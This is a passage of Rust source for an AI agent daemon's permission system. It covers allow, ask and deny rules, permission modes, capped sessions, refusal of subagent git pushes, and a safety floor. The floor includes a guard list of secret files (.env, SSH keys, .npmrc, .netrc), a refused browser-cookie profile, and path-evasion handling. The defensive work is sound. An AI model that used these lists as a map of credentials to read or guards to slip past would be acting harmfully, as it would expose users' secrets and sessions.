//! Permission rules: allow, ask, or deny a tool call by tool name and an argument pattern (a
//! command prefix for `run_command`, a path glob for the file tools). Rules come from two
//! scopes, global and the session's environment, and are evaluated together:
//!
//! 1. Every rule whose tool and pattern match the call is collected.
//! 2. A matching environment rule overrides the matching global rules of equal specificity
//!    (same tool exactness and the same number of literal pattern characters).
//! 3. Of what is left, deny wins over ask, and ask over allow.
//!
//! No matching rule leaves the call to the tool's default (reads run, writes and commands ask).
//! A command line is split at `;`, `&&`, `||`, `|`, `&`, and newlines, and each part is matched
//! on its own: any part denied denies the line, any part asked asks, and the line is allowed only
//! when every part is. Allow rules with a pattern never match a line with command substitution
//! (`` ` ``, `$(`, `<(`, `>(`) or output redirection to a file, so `cargo test > ~/.bashrc` is not
//! allowed by `cargo test`. Rules are a convenience on top of the folder sandbox and isolation
//! tiers, not a sandbox of their own.

use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, PoisonError, RwLock};

use imperium_api::{PathGrant, PermissionMode, PermissionRule, RuleAction, SubagentPush};

/// The tool whose rule patterns are command prefixes.
pub const COMMAND_TOOL: &str = "run_command";

/// Longest tool name or pattern a rule may have.
const MAX_RULE_TEXT: usize = 500;

/// What a call is about, for matching rule patterns.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Target {
    /// A command line (`run_command`).
    Command(String),
    /// A file tool's path: absolute with `/` separators, and relative to the working directory
    /// when it lies inside it.
    Path {
        absolute: String,
        relative: Option<String>,
    },
    /// Any other tool: only rules without a pattern match.
    Other,
}

/// Rules that may change while sessions run: sessions hold the handle, so a change (such as
/// "always allow" from an approval) applies from their next call.
#[derive(Debug, Clone, Default)]
pub struct SharedRules(Arc<RwLock<Vec<PermissionRule>>>);

impl SharedRules {
    pub fn new(rules: Vec<PermissionRule>) -> Self {
        SharedRules(Arc::new(RwLock::new(rules)))
    }

    pub fn get(&self) -> Vec<PermissionRule> {
        self.0
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .clone()
    }

    pub fn set(&self, rules: Vec<PermissionRule>) {
        *self.0.write().unwrap_or_else(PoisonError::into_inner) = rules;
    }
}

/// A session's permission mode, shared by its agents so a change applies from their next call.
/// It also holds the session's "capped" count: while a turn the daemon started from text other
/// people wrote runs, every call that is not a read asks (see [`Permissions::judge`]).
#[derive(Debug, Clone, Default)]
pub struct SharedMode(
    Arc<RwLock<PermissionMode>>,
    Arc<AtomicUsize>,
    Arc<AtomicBool>,
);

impl SharedMode {
    pub fn new(mode: PermissionMode) -> Self {
        SharedMode(Arc::new(RwLock::new(mode)), Arc::default(), Arc::default())
    }

    /// Whether a capped turn is running (any number of holders), or the session is capped for
    /// its whole life.
    pub fn is_capped(&self) -> bool {
        self.1.load(Ordering::SeqCst) > 0 || self.2.load(Ordering::SeqCst)
    }

    /// Caps the session for its whole life: nothing lifts it.
    pub fn cap_for_life(&self) {
        self.2.store(true, Ordering::SeqCst);
    }

    /// Whether the session is capped for its whole life.
    pub fn is_standing(&self) -> bool {
        self.2.load(Ordering::SeqCst)
    }

    pub fn cap(&self) {
        self.1.fetch_add(1, Ordering::SeqCst);
    }

    /// Starts a cap only when none is held, as one step: false when another holder has one.
    pub fn try_cap(&self) -> bool {
        self.1
            .compare_exchange(0, 1, Ordering::SeqCst, Ordering::SeqCst)
            .is_ok()
    }

    pub fn uncap(&self) {
        let mut current = self.1.load(Ordering::SeqCst);
        while current > 0 {
            match self
                .1
                .compare_exchange(current, current - 1, Ordering::SeqCst, Ordering::SeqCst)
            {
                Ok(_) => break,
                Err(now) => current = now,
            }
        }
    }

    pub fn get(&self) -> PermissionMode {
        *self.0.read().unwrap_or_else(PoisonError::into_inner)
    }

    pub fn set(&self, mode: PermissionMode) {
        *self.0.write().unwrap_or_else(PoisonError::into_inner) = mode;
    }
}

/// A session's rules: the global ones and its environment's, and its permission mode.
#[derive(Debug, Clone, Default)]
pub struct Permissions {
    pub global: SharedRules,
    pub environment: SharedRules,
    pub mode: SharedMode,
    /// Rules fixed for the session when it started, counted with its environment's: the ask
    /// and deny rules of the environment's own configuration file.
    fixed: Vec<PermissionRule>,
    /// What a subagent's `git push` does (`permissions.subagent_push`), for the session.
    subagent_push: SubagentPush,
}

impl PartialEq for Permissions {
    fn eq(&self, other: &Self) -> bool {
        Arc::ptr_eq(&self.global.0, &other.global.0)
            && Arc::ptr_eq(&self.environment.0, &other.environment.0)
            && Arc::ptr_eq(&self.mode.0, &other.mode.0)
            && self.fixed == other.fixed
            && self.subagent_push == other.subagent_push
    }
}

impl Eq for Permissions {}

impl Permissions {
    pub fn new(global: SharedRules, environment: SharedRules) -> Self {
        Permissions {
            global,
            environment,
            mode: SharedMode::default(),
            fixed: Vec::new(),
            subagent_push: SubagentPush::default(),
        }
    }

    /// The same rules with what a subagent's `git push` does set (`permissions.subagent_push`,
    /// `deny` unless the user relaxed it).
    pub fn with_subagent_push(self, subagent_push: SubagentPush) -> Self {
        Permissions {
            subagent_push,
            ..self
        }
    }

    /// Who makes a call, for [`Self::judge`]: the root agent, or a subagent held to this
    /// session's `permissions.subagent_push`.
    pub fn caller(&self, subagent: bool) -> Caller {
        if subagent {
            Caller::subagent(self.subagent_push)
        } else {
            Caller::ROOT
        }
    }

    /// The same rules with `rules` added for this session. They are evaluated apart from the
    /// global and environment rules and the stronger action wins, so a fixed `ask` never
    /// weakens a `deny`.
    pub fn with_fixed_rules(self, rules: Vec<PermissionRule>) -> Self {
        Permissions {
            fixed: rules,
            ..self
        }
    }

    /// The same rules with each deny or ask rule whose absolute pattern names a path under
    /// `from` repeated for the same path under `to`: the session works in a copy of `from`, and
    /// a rule written for the original must cover the copy as well. Allow rules are not
    /// repeated (the copy gets no more freedom than the original).
    pub fn with_paths_mirrored(self, from: &[&str], to: &str) -> Self {
        let normal = |path: &str| path.replace('\\', "/").trim_end_matches('/').to_string();
        let to = normal(to);
        let from: Vec<String> = from.iter().map(|path| normal(path)).collect();
        let fold = cfg!(windows);
        let mut mirrored = Vec::new();
        let all = self
            .global
            .get()
            .into_iter()
            .chain(self.environment.get())
            .chain(self.fixed.iter().cloned());
        for rule in all {
            if rule.action == RuleAction::Allow {
                continue;
            }
            let pattern = expand_home(&rule.pattern).replace('\\', "/");
            if !is_absolute_pattern(pattern.trim()) {
                continue;
            }
            let pattern = pattern.trim();
            for root in &from {
                let Some(head) = pattern.get(..root.len()) else {
                    continue;
                };
                let same = if fold {
                    head.eq_ignore_ascii_case(root)
                } else {
                    head == root
                };
                let rest = &pattern[root.len()..];
                if same && (rest.is_empty() || rest.starts_with('/')) {
                    mirrored.push(PermissionRule {
                        pattern: format!("{to}{rest}"),
                        ..rule.clone()
                    });
                    break;
                }
            }
        }
        let mut fixed = self.fixed;
        fixed.extend(mirrored);
        Permissions { fixed, ..self }
    }

    /// The same rules, starting in `mode` (a handle of its own, not shared with `self`).
    pub fn with_mode(self, mode: PermissionMode) -> Self {
        Permissions {
            mode: SharedMode::new(mode),
            ..self
        }
    }

    /// What the rules say about a call to `tool` on `target`; `None` when no rule matches.
    pub fn evaluate(&self, tool: &str, target: &Target) -> Option<RuleAction> {
        let own = evaluate(&self.global.get(), &self.environment.get(), tool, target);
        if self.fixed.is_empty() {
            return own;
        }
        // The fixed rules are not subject to "an environment rule overrides a global one of equal
        // specificity": they only add to what the user's rules say, so they can make a call
        // ask or deny but never undo the user's deny.
        own.max(evaluate(&[], &self.fixed, tool, target))
    }

    /// Whether any rule could ask about or deny something, so callers can skip per-file checks
    /// without.
    pub fn has_ask_or_deny_rules(&self) -> bool {
        self.global
            .get()
            .iter()
            .chain(self.environment.get().iter())
            .chain(self.fixed.iter())
            .any(|rule| rule.action != RuleAction::Allow)
    }

    /// The session's permission mode now.
    pub fn mode(&self) -> PermissionMode {
        self.mode.get()
    }

    /// Judges a call `caller` makes to `tool` on `target` of kind `kind`: what the rules say,
    /// whether the safety floor covers it, and what the mode then makes of both
    /// ([`decide_call`]). The floor is [`safety_floor`] of the call unless the caller knows
    /// better and gives `floor_override` (a provider tool that asks every time is a floored
    /// call).
    ///
    /// A subagent's `git push` that the command-line reader read (any spelling, see [`Caller`])
    /// is refused in every mode ([`Refusal::SubagentPush`]), or asks every time when the user
    /// relaxed it (`permissions.subagent_push = "ask"`); only the root agent publishes. A push
    /// only guessed from the words of a line that could not be read asks, floored, in every
    /// mode. Neither a rule nor an answer to an earlier question lifts either.
    pub fn judge(
        &self,
        caller: Caller,
        tool: &str,
        target: &Target,
        kind: CallKind,
        floor_override: Option<bool>,
    ) -> Judgement {
        let rule = self.evaluate(tool, target);
        // Writing the user's own configuration is refused before anyone is asked.
        if kind == CallKind::Edit
            && let Target::Path { absolute, .. } = target
            && refused_write(absolute)
        {
            return Judgement {
                decision: Decision::Refuse(Refusal::Configuration),
                rule,
                floored: true,
            };
        }
        // So is a command that changes what only the user may (the trusted projects).
        if let (CallKind::Execute, Target::Command(line)) = (kind, target)
            && crate::floor::command_refused(line)
        {
            return Judgement {
                decision: Decision::Refuse(Refusal::Protected),
                rule,
                floored: true,
            };
        }
        let mut floored = floor_override.unwrap_or_else(|| safety_floor(kind, target));
        if let (CallKind::Execute, Target::Command(line), true) = (kind, target, caller.subagent) {
            let git = crate::git_rules::scan(line);
            if git.push && caller.subagent_push == SubagentPush::Deny {
                return Judgement {
                    decision: Decision::Refuse(Refusal::SubagentPush),
                    rule,
                    floored: true,
                };
            }
            // A push read with the setting relaxed, or one only guessed: asked every time.
            floored |= git.push || git.may_push;
        }
        let mut decision = decide_call(self.mode(), kind, rule, floored);
        // A capped turn asks for everything but a read, whatever the tool's default is (web
        // search and fetch, browser, MCP and extension tools on an allow list, ...) and
        // whatever rules, session approvals or pre-approval say. Deny rules and plan mode
        // still refuse.
        if self.is_capped()
            && kind != CallKind::Read
            && matches!(decision, Decision::Run | Decision::Ask { .. })
        {
            decision = Decision::Ask { sticky: false };
            // Like the safety floor: a tool the session was started with pre-approved, and the
            // auto-mode classifier, do not settle it.
            floored = true;
        }
        Judgement {
            decision,
            rule,
            floored,
        }
    }

    /// Whether a capped turn is running, or the session is capped for its whole life.
    pub fn is_capped(&self) -> bool {
        self.mode.is_capped()
    }

    /// Caps the session for its whole life (a session started from text other people wrote).
    pub fn cap_for_life(&self) {
        self.mode.cap_for_life();
    }

    /// Whether the session is capped for its whole life.
    pub fn is_standing(&self) -> bool {
        self.mode.is_standing()
    }

    /// Starts a capped turn: until the matching [`Self::uncap`], every call but a read asks.
    pub fn cap(&self) {
        self.mode.cap();
    }

    pub fn uncap(&self) {
        self.mode.uncap();
    }

    /// Like [`Self::cap`], but only when no cap is held; whether it was taken.
    pub fn try_cap(&self) -> bool {
        self.mode.try_cap()
    }

    /// Changes the session's permission mode from its agents' next calls on.
    pub fn set_mode(&self, mode: PermissionMode) {
        self.mode.set(mode);
    }
}

/// What a call does, for the permission mode.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CallKind {
    /// Reads, listings, searches: never changes anything.
    Read,
    /// Creates or changes files (`write_file`, `edit_file`).
    Edit,
    /// Runs a command.
    Execute,
    /// Another tool (MCP, web, browser, media, app config): `asks` is whether it asks by default.
    Other { asks: bool },
}

/// How [`Permissions::judge`] judged a call.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Judgement {
    /// What happens to the call.
    pub decision: Decision,
    /// What the rules said about it, if any matched.
    pub rule: Option<RuleAction>,
    /// Whether the safety floor covered it: its approval is asked for every time.
    pub floored: bool,
}

/// What happens to a call.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decision {
    /// Runs without asking.
    Run,
    /// Asks the user. With `sticky`, a tool the user allowed for the session runs without
    /// asking again; without it (ask-every-time mode, the safety floor) it asks every time.
    Ask { sticky: bool },
    /// Refused without asking.
    Refuse(Refusal),
}

/// Why a call was refused.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Refusal {
    /// A deny rule matched.
    Rule,
    /// The session is in plan mode, which only reads.
    Plan,
    /// A command would change what only the user may (`mcp.trusted_projects`): refused in every
    /// mode, whatever a rule or an answer says.
    Protected,
    /// A file tool would write what the daemon loads as the user's own configuration
    /// ([`refuse_writes_under`]): refused in every mode, whatever a rule or an answer says.
    Configuration,
    /// A subagent's command would `git push` ([`Caller`]): refused in every mode, whatever a
    /// rule says, unless the user set `permissions.subagent_push` to `ask`.
    SubagentPush,
}

/// Who makes a call: the root agent, or a subagent, which the floor holds to one rule more. Only
/// the root agent pushes; a subagent hands its commits back to the agent that started it, so its
/// `git push` (read through the command-line reader) is refused
/// whatever the permission mode, rules and earlier answers say, or asks every time with
/// `permissions.subagent_push = "ask"`. Auto-fix sessions are root sessions and are not held to
/// it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Caller {
    /// The call comes from a subagent.
    pub subagent: bool,
    /// What a subagent's push does (`permissions.subagent_push`).
    pub subagent_push: SubagentPush,
}

impl Caller {
    /// The root agent: nothing is added to the floor.
    pub const ROOT: Caller = Caller {
        subagent: false,
        subagent_push: SubagentPush::Deny,
    };

    /// A subagent, whose push is handled as `push` says.
    #[must_use]
    pub const fn subagent(push: SubagentPush) -> Caller {
        Caller {
            subagent: true,
            subagent_push: push,
        }
    }
}

/// How a call is decided from the session's mode, the matching rules' action (`rule`), and
/// whether the built-in safety floor covers it (`floor`, see [`safety_floor`]).
///
/// Deny rules win in every mode. Plan mode refuses edits, commands, and tools that would ask.
/// The safety floor asks (every time) in every other mode, whatever the allow rules say. Ask
/// rules ask every time in every mode, even for a tool allowed for the session; otherwise:
///
/// | Mode | Read | Edit | Execute | Other tools |
/// |---|---|---|---|---|
/// | `ask` | runs | asks every time | asks every time | ask every time if they ask by default |
/// | `default` | runs | allow rule or ask | allow rule or ask | allow rule, else their default |
/// | `auto` | as `default` | as `default` | as `default` | as `default` |
/// | `accept_edits` | runs | runs | allow rule or ask | allow rule, else their default |
/// | `plan` | runs | refused | refused | refused if they would ask |
/// | `full` | runs | runs | runs | run |
///
/// `auto` decides exactly as `default` does: the classifier that makes it different lives in the
/// engine and sees only a call this function says would ask with `sticky` set (never a floored
/// call, an ask rule's call, or a refusal), so nothing it says can reach a call that must ask.
pub fn decide_call(
    mode: PermissionMode,
    kind: CallKind,
    rule: Option<RuleAction>,
    floor: bool,
) -> Decision {
    if rule == Some(RuleAction::Deny) {
        return Decision::Refuse(Refusal::Rule);
    }
    let asks_by_default = match kind {
        CallKind::Read => false,
        CallKind::Edit | CallKind::Execute => true,
        CallKind::Other { asks } => asks,
    };
    // An ask rule asks every time: an "always this session" approval does not lift it.
    let ask_rule = rule == Some(RuleAction::Ask);
    if mode == PermissionMode::Plan {
        return if kind == CallKind::Read || !(asks_by_default || ask_rule) {
            if ask_rule {
                Decision::Ask { sticky: false }
            } else {
                Decision::Run
            }
        } else {
            Decision::Refuse(Refusal::Plan)
        };
    }
    if (floor && kind != CallKind::Read) || ask_rule {
        return Decision::Ask { sticky: false };
    }
    let allowed = rule == Some(RuleAction::Allow);
    let ask = match mode {
        PermissionMode::Ask => {
            return if asks_by_default {
                Decision::Ask { sticky: false }
            } else {
                Decision::Run
            };
        }
        PermissionMode::Full => false,
        PermissionMode::AcceptEdits if kind == CallKind::Edit => false,
        _ => asks_by_default && !allowed,
    };
    if ask {
        Decision::Ask { sticky: true }
    } else {
        Decision::Run
    }
}

/// Whether a settings key (`runtime.llamacpp.custom_path`, `runtime.ncm`, ...) names a runtime
/// binary, a path, extra arguments, a version, an image or the update policy, or is a whole
/// `runtime` table: what the daemon would launch or fetch. The command-line floor and the
/// daemon's `config.set` both use it. Case-insensitive; a false alarm only asks or refuses.
pub fn runtime_binary_key(key: &str) -> bool {
    const RISKY: &[&str] = &[
        "custom_path",
        "command",
        "extra_args",
        "update",
        "auto_install",
        "find_existing",
        "backend",
        "version",
        "docker_image",
        "wsl_distro",
    ];
    let key = key.to_ascii_lowercase();
    let Some(tail) = key.strip_prefix("runtime") else {
        return false;
    };
    if tail.is_empty() || matches!(tail, ".llamacpp" | ".vllm" | ".ncm") {
        return true;
    }
    tail.starts_with('.') && RISKY.iter().any(|name| tail.contains(name))
}

/// Whether a settings key is `mcp.trusted_projects` (or the table holding it, `mcp`): the user's
/// own list of folders whose MCP servers may start. Case-insensitive.
pub fn trusted_projects_key(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    key == "mcp" || key.starts_with("mcp.trusted_projects")
}

/// Whether a settings key is `limits` or inside it: the caps on every process Imperium starts.
/// Raising one, or turning the watchdog off, is the user's own call, so the command-line floor
/// asks about every change an agent makes to one. Case-insensitive.
pub fn limits_key(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    key == "limits" || key.starts_with("limits.")
}

/// Whether a settings key is `hardware.ram_mb` (or the table holding it): the memory every `auto`
/// cap is a share of, so a larger value raises them all. Case-insensitive.
pub fn ram_override_key(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    key == "hardware" || key == "hardware.ram_mb"
}

/// Whether a settings key is `limits.mode` (or the whole `limits` table, which holds it): caps
/// on or off. An agent never changes it, so the command-line floor refuses outright.
pub fn limits_mode_key(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    key == "limits" || key == "limits.mode"
}

/// Whether only a process of the user's own may change this settings key through the daemon:
/// a runtime binary, path, arguments or update policy, or the trusted projects.
pub fn user_only_setting(key: &str) -> bool {
    runtime_binary_key(key) || trusted_projects_key(key)
}

/// Folders the daemon asks the floor to guard, as normalised text (see [`protect_dir`]).
static PROTECTED_DIRS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

fn normalise_dir(path: &str) -> String {
    let path = path.replace('\\', "/");
    let path = path.strip_prefix("//?/").unwrap_or(&path);
    let path = path.trim_end_matches('/');
    if cfg!(any(windows, target_os = "macos")) {
        path.to_lowercase()
    } else {
        path.to_string()
    }
}

/// Makes writing under `dir` something the safety floor always asks about, like a `.git`
/// folder: the daemon uses it for the user's installed mods, whose files are what an approval
/// vouches for. A process-wide list (every daemon in the process adds its own folders).
///
/// Both the path as given and the one it resolves to (its nearest existing ancestor made
/// canonical, the rest appended, as the file tools resolve a path) are guarded, so a folder
/// reached through a symbolic link, a junction, an 8.3 name or a redirected config folder is
/// still covered.
pub fn protect_dir(dir: &std::path::Path) {
    register(&PROTECTED_DIRS, dir);
}

/// The prefix of Imperium's own secret names (`imperium.cloud`, ...): `imperium secret set|delete`
/// of one is the user's own call ([`user_only_call`]).
pub const IMPERIUM_SECRET_PREFIX: &str = "imperium.";

/// Folders whose writes are the user's alone to approve ([`protect_dir_for_user`]).
static USER_ONLY_DIRS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

/// [`protect_dir`] for a folder only the user may approve changes to: a write under it asks
/// every time, a command line that names it asks every time ([`guard_commands_naming`]), and the
/// question is marked `user_only` ([`user_only_call`]), so a harness answering for an agent must
/// not answer it. The daemon uses it for `<data>/cloud/` (the Imperium Cloud account, the local
/// caps, the catalogue). A process-wide list, like [`protect_dir`]'s.
pub fn protect_dir_for_user(dir: &std::path::Path) {
    register(&PROTECTED_DIRS, dir);
    register(&COMMAND_GUARDED_DIRS, dir);
    register(&USER_ONLY_DIRS, dir);
}

/// Whether the question a floored call asks is the user's alone (`user_only` on its
/// `permission_requested`): a command that signs Imperium Cloud in or out, changes its local
/// caps (`imperium cloud login|logout|limits`) or writes or deletes one of Imperium's own
/// secrets (`imperium secret set|delete imperium.…`), a command naming a folder of
/// [`protect_dir_for_user`], and a write under one. Like the rest of the floor this reads the
/// command line: it stops the plain case, not an agent set on evading it.
pub fn user_only_call(kind: CallKind, target: &Target) -> bool {
    match (kind, target) {
        (CallKind::Execute, Target::Command(line)) => {
            crate::floor::cloud_account_command(line) || line_names_any(&USER_ONLY_DIRS, line)
        }
        (CallKind::Edit, Target::Path { absolute, .. }) => under_any(&USER_ONLY_DIRS, absolute),
        _ => false,
    }
}

/// Whether `line` names a folder of `list` (as [`command_names_guarded_dir`] reads a line).
fn line_names_any(list: &std::sync::Mutex<Vec<String>>, line: &str) -> bool {
    let flat = normalise_dir(&line.replace(['"', '\''], ""));
    list.lock()
        .unwrap_or_else(PoisonError::into_inner)
        .iter()
        .any(|dir| flat.contains(dir.as_str()))
}

/// Adds `path` as given and as it resolves (see [`protect_dir`]) to `list`.
fn register(list: &std::sync::Mutex<Vec<String>>, path: &std::path::Path) {
    let mut forms = vec![normalise_dir(&path.to_string_lossy())];
    if let Some(resolved) = resolved_form(path) {
        forms.push(normalise_dir(&resolved.to_string_lossy()));
    }
    let mut entries = list.lock().unwrap_or_else(PoisonError::into_inner);
    for form in forms {
        if !form.is_empty() && !entries.contains(&form) {
            entries.push(form);
        }
    }
}

/// Folders and files the file tools refuse to write, whatever the mode, rules or answers. The
/// list is process-wide and de-duplicated: every daemon in the process adds its own paths, a path
/// added twice (as given and as it resolves) is kept once, and nothing removes one.
static REFUSED_WRITES: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

/// Makes `write_file` and `edit_file` refuse (not ask) any write to `path`, or under it when it
/// is a folder: the daemon uses it for what it loads as the user's own and runs or follows,
/// the user's skills, agents, commands, mods and plugins folders and `config.toml`. A write there
/// would plant an extension no one approved. Both the path as given and the one it resolves to
/// are refused, as for [`protect_dir`]. A process-wide list.
pub fn refuse_writes_under(path: &std::path::Path) {
    register(&REFUSED_WRITES, path);
}

/// Whether a write to `absolute` is refused ([`refuse_writes_under`]). Compared folded both ways
/// (lower and upper case), as the workspace compares its configuration files: some file systems
/// fold `ſ` to `S`, which lowercasing alone does not undo.
pub fn refused_write(absolute: &str) -> bool {
    under_any(&REFUSED_WRITES, absolute)
}

/// Folders the file tools neither read nor write, and that a command naming them asks about
/// every time ([`refuse_access_under`]). Process-wide, like [`REFUSED_WRITES`].
static REFUSED_ACCESS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

/// What a file tool tells the agent when it is refused a path under [`refuse_access_under`].
pub const REFUSED_ACCESS_ADVICE: &str = "this path is the profile of the browser agents drive, which holds the user's sign-ins and cookies, so file tools never read or write it, in any permission mode; use the browser tools to work with pages";

/// Makes every file tool refuse (not ask) `path` and anything under it, for reading as for
/// writing, and a search leave it out; and makes the safety floor ask about every command that
/// names it. The daemon uses it for the signed-in browser profile (`<data>/browser`), whose
/// cookies would hand an agent the user's sessions on every site. Both the path as given and the
/// one it resolves to are covered, as for [`protect_dir`]. A process-wide list.
///
/// The command check reads the command line, like the rest of the floor: it is a guard against
/// mistakes, not a boundary. The OS isolation tier hides the folder from commands outright.
pub fn refuse_access_under(path: &std::path::Path) {
    register(&REFUSED_ACCESS, path);
}

/// Whether `absolute` is under a folder of [`refuse_access_under`].
pub fn refused_access(absolute: &str) -> bool {
    under_any(&REFUSED_ACCESS, absolute)
}

/// Whether a command line names a folder of [`refuse_access_under`] (or something in it), in
/// any spelling of its separators and, on Windows and macOS, of its case.
fn names_refused_access(line: &str) -> bool {
    // `C:\Users`, `C:\\Users` (escaped once more) and `C:/Users` are one spelling here.
    let single = |text: &str| {
        let mut text = text.replace('\\', "/");
        while text.contains("//") {
            text = text.replace("//", "/");
        }
        text
    };
    let line = single(line);
    let line = if cfg!(any(windows, target_os = "macos")) {
        line.to_lowercase()
    } else {
        line
    };
    REFUSED_ACCESS
        .lock()
        .unwrap_or_else(PoisonError::into_inner)
        .iter()
        .any(|entry| line.contains(single(entry).as_str()))
}

/// Whether `absolute` is `list`'s entry or under one, compared folded both ways.
fn under_any(list: &std::sync::Mutex<Vec<String>>, absolute: &str) -> bool {
    let path = normalise_dir(absolute);
    let upper = path.to_uppercase();
    let under = |path: &str, entry: &str| path == entry || path.starts_with(&format!("{entry}/"));
    list.lock()
        .unwrap_or_else(PoisonError::into_inner)
        .iter()
        .any(|entry| {
            under(&path, entry)
                || (cfg!(any(windows, target_os = "macos")) && under(&upper, &entry.to_uppercase()))
        })
}

/// Folders a command line may not name without asking: the installed runtimes, whose binaries
/// file tools may not write and a command (`cp x <data>/runtimes/...`) could. Process-wide, like
/// [`REFUSED_WRITES`].
static COMMAND_GUARDED_DIRS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

/// Makes any command line that names `dir` (as given or as it resolves) something the safety
/// floor asks about every time. A line is read as text, so a path built by the shell (`$X/...`) is
/// not seen: a stated limit.
pub fn guard_commands_naming(dir: &std::path::Path) {
    register(&COMMAND_GUARDED_DIRS, dir);
}

/// Whether `line` names a folder given to [`guard_commands_naming`].
fn command_names_guarded_dir(line: &str) -> bool {
    let flat = normalise_dir(&line.replace(['"', '\''], ""));
    COMMAND_GUARDED_DIRS
        .lock()
        .unwrap_or_else(PoisonError::into_inner)
        .iter()
        .any(|dir| flat.contains(dir.as_str()))
}

/// Whether `absolute` is a file a project uses to add extensions or change what the daemon
/// starts for it: `.imperium/` or `.claude/` `skills`, `commands` or `agents`, `.mcp.json`, and
/// `.imperium/config.toml` or `config.local.toml` (they can add plugin folders and MCP servers).
/// Matched by name wherever the project is, after the folding the workspace's configuration-file
/// check does (case both ways, no `:stream`, no trailing dots or spaces), so no spelling of
/// one slips by; over-matching is harmless, a write there only asks.
pub fn project_extension_file(absolute: &str) -> bool {
    // Tidied without touching the file system: `.` and `..` parts are resolved lexically, so
    // `.claude/./skills` and `.claude/sub/../skills` are `.claude/skills`. A part is what it is
    // before any `:stream` and without trailing dots or spaces (`..` itself is read first).
    let mut parts: Vec<String> = Vec::new();
    for part in absolute.split('/').filter(|part| !part.is_empty()) {
        match part {
            "." => {}
            ".." => {
                parts.pop();
            }
            _ => {
                let name = part.split(':').next().unwrap_or_default();
                parts.push(name.trim_end_matches(['.', ' ']).to_string());
            }
        }
    }
    let is = |name: &str, want: &str| {
        name.to_lowercase() == want || name.to_uppercase() == want.to_uppercase()
    };
    if parts.last().is_some_and(|last| is(last, ".mcp.json")) {
        return true;
    }
    // A plugin's code-running parts, whenever its folder was registered: `hooks/hooks.json`, and
    // anything in a `.claude-plugin` folder (its manifest, which can point hooks and servers
    // anywhere).
    if parts
        .windows(2)
        .any(|pair| is(&pair[0], "hooks") && is(&pair[1], "hooks.json"))
        || parts
            .iter()
            .take(parts.len().saturating_sub(1))
            .any(|part| is(part, ".claude-plugin"))
    {
        return true;
    }
    parts.windows(2).any(|pair| {
        let (folder, name) = (&pair[0], &pair[1]);
        let tool_folder = is(folder, ".imperium") || is(folder, ".claude");
        (tool_folder
            && ["skills", "commands", "agents"]
                .iter()
                .any(|want| is(name, want)))
            || (is(folder, ".imperium")
                && ["config.toml", "config.local.toml"]
                    .iter()
                    .any(|want| is(name, want)))
    })
}

/// What a file tool tells the agent when a write is refused ([`refused_write`]).
pub const REFUSED_WRITE_ADVICE: &str = "this path holds what Imperium loads as the user's own configuration (skills, plugins, mods, agents, commands, config.toml), so file tools never write there, in any permission mode. To add a skill, plugin or mod use install_extension, which asks the user and then needs their approval in the Imperium desktop app; to change the configuration, ask the user to do it in the app";

/// `path` with its nearest existing ancestor canonicalised and the missing rest appended.
fn resolved_form(path: &std::path::Path) -> Option<std::path::PathBuf> {
    let mut existing = path;
    let mut missing = Vec::new();
    while !existing.exists() {
        missing.push(existing.file_name()?.to_owned());
        existing = existing.parent()?;
    }
    let mut resolved = existing.canonicalize().ok()?;
    for name in missing.into_iter().rev() {
        resolved.push(name);
    }
    Some(resolved)
}

fn in_protected_dir(absolute: &str) -> bool {
    let path = normalise_dir(absolute);
    PROTECTED_DIRS
        .lock()
        .unwrap_or_else(PoisonError::into_inner)
        .iter()
        .any(|dir| path == *dir || path.starts_with(&format!("{dir}/")))
}

/// Built-in ask rules for writing files that hold secrets.
const FLOOR_PATHS: &[&str] = &[
    ".env",
    ".env.*",
    "*.pem",
    "*.key",
    "id_rsa*",
    "id_ed25519*",
    "id_ecdsa*",
    ".npmrc",
    ".pypirc",
    ".netrc",
    // The daemon's record of which mod permissions the user approved.
    "mod-approvals.json",
    // The daemon's records of installed plugins and their approvals, the marker that says the
    // first-start migration ran, and its cache of what each marketplace lists.
    "plugin-installs.json",
    "skill-installs.json",
    "plugin-migration.json",
    "marketplaces.json",
    // The encrypted secret file used where there is no OS keychain, and its scratch files
    // (`secrets.key` is already covered by `*.key`).
    "secrets.enc",
    "secrets.*.tmp",
    "secrets.lock",
    // Which secret store the daemon uses; the CLI follows it.
    "secrets.backend",
];

/// The file-name patterns the safety floor guards as secrets (`.env`, `*.pem`, `id_rsa*`, the
/// daemon's own record and secret files, and the like), for code that must leave the same files
/// out, such as a copy of a workspace.
#[must_use]
pub fn floor_path_patterns() -> &'static [&'static str] {
    FLOOR_PATHS
}

/// Whether the built-in safety floor covers a call: a destructive command (see
/// [`crate::floor`]) or one that names a folder of [`refuse_access_under`] (the browser
/// profile), or writing a file that holds secrets or lies under any `.git` folder (a
/// repository's own, or a linked worktree's main repository's). File reads are never covered:
/// the file tools refuse the folders of [`refuse_access_under`] themselves.
///
/// The floor is a best-effort guard against an agent's mistakes, not a security boundary: it
/// reads the command line, unwrapping common shells and wrappers, but cannot see what a script
/// or program does.
pub fn safety_floor(kind: CallKind, target: &Target) -> bool {
    match (kind, target) {
        (CallKind::Execute, Target::Command(line)) => {
            crate::floor::dangerous_command(line)
                || command_names_guarded_dir(line)
                || names_refused_access(line)
        }
        (CallKind::Edit, Target::Path { absolute, .. }) => {
            let fold = cfg!(any(windows, target_os = "macos"));
            let in_git = absolute.split('/').any(|part| {
                if fold {
                    part.eq_ignore_ascii_case(".git")
                } else {
                    part == ".git"
                }
            });
            in_git
                || project_extension_file(absolute)
                || in_protected_dir(absolute)
                || FLOOR_PATHS.iter().any(|pattern| {
                    path_matches(pattern, absolute, None)
